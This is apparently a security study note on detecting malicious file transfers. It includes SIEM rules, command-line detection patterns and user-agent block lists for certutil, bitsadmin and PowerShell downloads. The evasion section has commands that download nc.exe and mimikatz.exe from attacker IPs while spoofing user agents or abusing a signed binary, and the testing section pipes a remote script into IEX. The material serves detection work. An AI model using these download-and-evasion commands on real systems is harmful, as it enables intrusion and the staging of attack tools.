# 
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ FT_HUB]]

> [!TLDR]
> **WHEN:** Monitoring network and host telemetry for data exfiltration, tool staging, or command-and-control (C2) communication.
>
> **FLOW:** BASELINE → MONITOR (UA, CLI, Network) → DETECT ANOMALY → INVESTIGATE → TUNE RULES
>
> **PRIMARY CHECKS:** Sysmon Event ID 4688 → Proxy/Firewall Logs → DNS Query Logs → SIEM UA baselines
>
> **GOAL:** Identify and block malicious file transfer activities (e.g., LOLBins, PowerShell downloads) while understanding attacker evasion techniques to build resilient, low-noise detection rules.

---

## 🎯 OBJECTIVE

Implement layered detection strategies to identify suspicious file transfer activities and understand the corresponding evasion techniques. This dual-purpose knowledge allows defenders to build robust, behavior-based monitoring and enables red teamers to test the efficacy of those controls without triggering immediate, noisy alerts.

---

# 🔎 01 — DISCOVERY (BASELINING)

## Automated

```powershell
# Windows: Extract common legitimate User-Agents from WinHTTP logs
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-WinHTTP/Analytic'; StartTime=(Get-Date).AddDays(-7)} | 
  Select-Object -ExpandProperty Message | Select-String "User-Agent" | Sort-Object | Get-Unique

# Linux: Extract common outbound HTTP clients from proxy/access logs
awk '{print $12}' /var/log/nginx/access.log | sort | uniq -c | sort -nr | head -20
```

## Manual

### Log Source Identification
- **Windows:** Sysmon (Event ID 1: Process Creation, Event ID 3: Network Connection), Security (Event ID 4688), PowerShell Script Block Logging (Event ID 4104).
- **Network:** Proxy logs (User-Agent, URI, Bytes Transferred), Firewall logs (Destination IP/Port), DNS logs (Query names, TXT record sizes).
- **Linux:** `auditd` (execve syscalls), `bash` history, web server access logs.

### Baseline Creation
> [!CHECK]  
> **Document the following for your environment:**
> - Legitimate User-Agent strings (e.g., Windows Update, AV updaters, approved browsers).
> - Normal processes that initiate outbound HTTP/S requests (e.g., `svchost.exe`, `MicrosoftEdgeUpdate.exe`).
> - Standard destination ports for web traffic (80, 443, 8080).

---

# 🧭 02 — DECISION TREE

```text
                     FILE TRANSFER ACTIVITY DETECTED
                          │
                          ▼
                 Is the User-Agent in the 
                 approved baseline?
                    │           │
                   NO           YES
                    │           │
                    ▼           ▼
              HIGH PRIORITY    Is the process 
              ALERT            making the request 
                    │          expected for this UA?
                    │                 │
                    │                NO
                    │                 │
                    ▼                 ▼
              Check Command-Line   Check for LOLBIN 
              for encoding/flags   usage (Certutil, BITS)
                    │                 │
                    └────────┬────────┘
                             ▼
                 Is the destination IP/Domain 
                 known or reputable?
                    │           │
                   NO           YES
                    │           │
                    ▼           ▼
              Block & Isolate  Check for Data 
              Endpoint         Exfiltration volume
                    │                 │
                    └────────┬────────┘
                             ▼
                 Investigate & Tune Detection Rules
```

---

# 💥 03 — DETECTION VECTORS

## Vector 1 — User-Agent (UA) Anomaly Detection

Attackers often use default tool UAs, which are easily flagged. Defenders should alert on known malicious or anomalous signatures.

### Known Malicious/Suspicious UAs
```text
# PowerShell
"WindowsPowerShell"
# Certutil
"Microsoft-CryptoAPI"
# BITS
"Microsoft BITS"
# WinHttpRequest
"WinHttp.WinHttpRequest"
# Python Requests
"python-requests"
# Curl
"curl/"
```

### SIEM Detection Rule (Splunk Example)
```splunk
index=proxy_logs 
| regex user_agent="(?i)(WindowsPowerShell|CryptoAPI|Microsoft BITS|python-requests|curl/)" 
| stats count by user_agent, src_ip, dest_ip, uri 
| where count > 0
```

---

## Vector 2 — Command-Line & Process Monitoring

Monitoring process creation and arguments is highly effective against LOLBins and scripted downloads.

### High-Risk Command-Line Patterns (Sysmon EID 4688 / Sysmon EID 1)
```text
# Certutil downloading
certutil.*(-urlcache|-verifyctl).*(-split|-f).*http

# Bitsadmin transferring
bitsadmin.*\/transfer.*http

# PowerShell encoded or web requests
powershell.*(-enc|-encodedcommand|-w hidden)
powershell.*Invoke-WebRequest.*-OutFile
powershell.*IEX.*DownloadString
```

### PowerShell Hunting Query
```powershell
Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4688} | 
  Where-Object { $_.Message -match "(?i)(certutil.*urlcache|bitsadmin.*transfer|powershell.*-enc)" } |
  Select-Object TimeCreated, @{Name='User';Expression={$_.Properties[1].Value}}, @{Name='CommandLine';Expression={$_.Properties[8].Value}}
```

---

## Vector 3 — Network & DNS Traffic Analysis

When host-based logging is bypassed, network telemetry provides the next best layer of visibility.

### Network Anomalies to Monitor
- **Unusual Ports:** Outbound HTTP/S traffic on non-standard ports (e.g., 8443, 8080, 4444).
- **DNS Tunneling:** Abnormally long DNS queries, high volume of TXT record requests, or queries to newly registered domains (NRDs).
- **Beaconing:** Regular, rhythmic outbound connections with consistent byte sizes (Jitter analysis).

### Network Hunting Query (PowerShell)
```powershell
# Monitor for connections to unusual high ports
Get-NetTCPConnection | Where-Object { $_.RemotePort -notin @(80, 443, 22, 3389, 53, 135, 139, 445) -and $_.State -eq 'Established' }
```

---

# 🛡️ 04 — EVASION & COUNTER-EVASION

> [!WARNING]  
> Understanding evasion is critical for defenders to tune rules and for red teamers to validate detection gaps.

### Evasion Technique 1: User-Agent Spoofing
Attackers can easily override default tool UAs to mimic legitimate browsers.
```powershell
# PowerShell UA Spoofing
$UA = [Microsoft.PowerShell.Commands.PSUserAgent]::Chrome
Invoke-WebRequest http://10.10.10.32/nc.exe -UserAgent $UA -OutFile "C:\temp\nc.exe"
```
**Counter-Evasion:** Do not rely *solely* on UA. Correlate UA with the **parent process** (e.g., `chrome.exe` making a request is normal; `powershell.exe` or `svchost.exe` using a Chrome UA is highly suspicious).

### Evasion Technique 2: LOLBins (Living Off The Land)
Using signed, native binaries to bypass application whitelisting and basic AV.
```cmd
# Using a lesser-known LOLBIN
GfxDownloadWrapper.exe "http://10.10.10.132/mimikatz.exe" "C:\Temp\nc.exe"
```
**Counter-Evasion:** Implement **Application Control** (WDAC/AppLocker) to restrict execution to approved directories. Monitor Sysmon for *any* execution of known LOLBins, regardless of the command-line arguments.

### Evasion Technique 3: Timing & Fragmentation
Adding random delays or splitting files to bypass volume-based DLP or rate-limiting.
```powershell
# Randomized delay
Start-Sleep -Seconds (Get-Random -Minimum 5 -Maximum 30)
# Split file transfer logic here
```
**Counter-Evasion:** Use **Behavioral Analytics** and Machine Learning to detect long-term patterns (e.g., total bytes exfiltrated over 24 hours) rather than single-event thresholds.

---

# 🧪 05 — VERIFICATION (Testing Detection)

> [!WARNING]  
> Detection rules must be tested regularly to ensure they fire as expected and do not generate excessive false positives.

### Atomic Red Team Testing
```powershell
# Install and run Atomic Red Team tests for file transfer
IEX (IWR 'https://raw.githubusercontent.com/redcanaryco/invoke-atomicredteam/master/install-atomicredteam.ps1' -UseBasicParsing)
Install-AtomicRedTeam -Force

# Test T1105 (Ingress Tool Transfer)
Invoke-AtomicTest T1105 -TestNumbers 1,2,3
```

### Manual Validation
1. Execute a known benign download using a suspicious method (e.g., `certutil -urlcache`).
2. Verify the SIEM/EDR generates an alert within the expected SLA (e.g., < 5 minutes).
3. Verify the alert contains sufficient context (User, Process, CommandLine, Destination IP).

---

# 🧹 06 — TUNING & REMEDIATION

> [!WARNING]  
> Overly broad detection rules lead to alert fatigue. Continuous tuning is required.

### Rule Tuning Workflow
1. **Identify False Positives:** Review alerts triggered by legitimate administrative tools or approved software updaters.
2. **Add Exceptions:** Scope the rule to exclude specific, verified legitimate processes, paths, or internal destination IPs.
   - *Bad Exception:* Exclude all `certutil.exe` activity.
   - *Good Exception:* Exclude `certutil.exe` ONLY when the parent process is `TrustedUpdater.exe` AND the destination is `internal-update-server.local`.
3. **Retest:** Ensure the tuned rule still catches the malicious variant.

---

# 🗺️ 07 — EXAM MENTAL MODEL

```text
FILE TRANSFER DETECTION
│
├── Anomalous User-Agent?
│      └── YES → Correlate with Parent Process (e.g., PowerShell using Chrome UA)
│
├── Suspicious Command-Line?
│      └── YES → Check for LOLBins (certutil, bitsadmin, wget, curl)
│
├── Network Anomaly?
│      └── YES → Check destination reputation, port, and data volume (DLP)
│
├── Evasion Attempted?
│      └── YES → Look for UA rotation, timing delays, or base64 encoding
│
└── Alert Generated?
       └── YES → Investigate → Tune Rule if False Positive → Document TTP
```

---

# ⚡ 08 — QUICK REFERENCE

|Goal|Query / Command|
|---|---|
|List PowerShell UAs|`[Microsoft.PowerShell.Commands.PSUserAgent].GetProperties() \| Select Name`|
|Spoof UA (PowerShell)|`Invoke-WebRequest <URL> -UserAgent ([Microsoft.PowerShell.Commands.PSUserAgent]::Chrome)`|
|Sysmon CLI Hunt (Certutil)|`EventID=1 AND Image ENDS WITH "certutil.exe" AND CommandLine CONTAINS "urlcache"`|
|Sysmon CLI Hunt (BITS)|`EventID=1 AND Image ENDS WITH "bitsadmin.exe" AND CommandLine CONTAINS "transfer"`|
|Splunk UA Hunt|`index=proxy \| regex user_agent="(?i)(WindowsPowerShell\|CryptoAPI)"`|
|Test Detection (ART)|`Invoke-AtomicTest T1105 -TestNumbers 1`|
|Check Outbound Ports|`Get-NetTCPConnection \| Where RemotePort -notin 80,443,22,3389`|

---

# 🛡️ 09 — DEFENSIVE BEST PRACTICES

1. **Layered Detection:** Never rely on a single indicator (e.g., just UA). Combine Process Creation (EID 4688), Network Connections (Sysmon EID 3), and Proxy Logs.
2. **Behavioral over Signature:** Focus on *what* the process is doing (e.g., `powershell.exe` making an outbound network connection) rather than just *what* it is named.
3. **Threat Intelligence Integration:** Feed known malicious IPs, domains, and file hashes into the SIEM for real-time correlation.
4. **Application Whitelisting:** Enforce strict execution policies (e.g., WDAC) to prevent unauthorized LOLBins from running in the first place.
5. **Continuous Baseline Updates:** As the environment changes (new software, new updates), update the legitimate UA and process baselines to prevent alert fatigue.

---

# 🧠 10 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the transfer occurred."**
> 
> The vulnerability is **the reliance on static, easily spoofed indicators (like User-Agents or simple blacklists) without correlating behavioral context (parent-child process relationships, network volume, and destination reputation).**

> [!TLDR]  
> **1. Establish a strict baseline → 2. Monitor CLI, UA, and Network layers → 3. Correlate anomalies (e.g., PowerShell + Chrome UA) → 4. Investigate and Tune → 5. Test regularly with Atomic Red Team.**

> [!WARNING]  
> **Blacklisting is a losing battle.** Attackers will always find a new LOLBIN or a new way to encode a payload. Focus on **whitelisting expected behavior** and detecting **deviations from the norm** through behavioral analytics and layered telemetry.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ FT_HUB]]  ·  Manual home → [[README]]

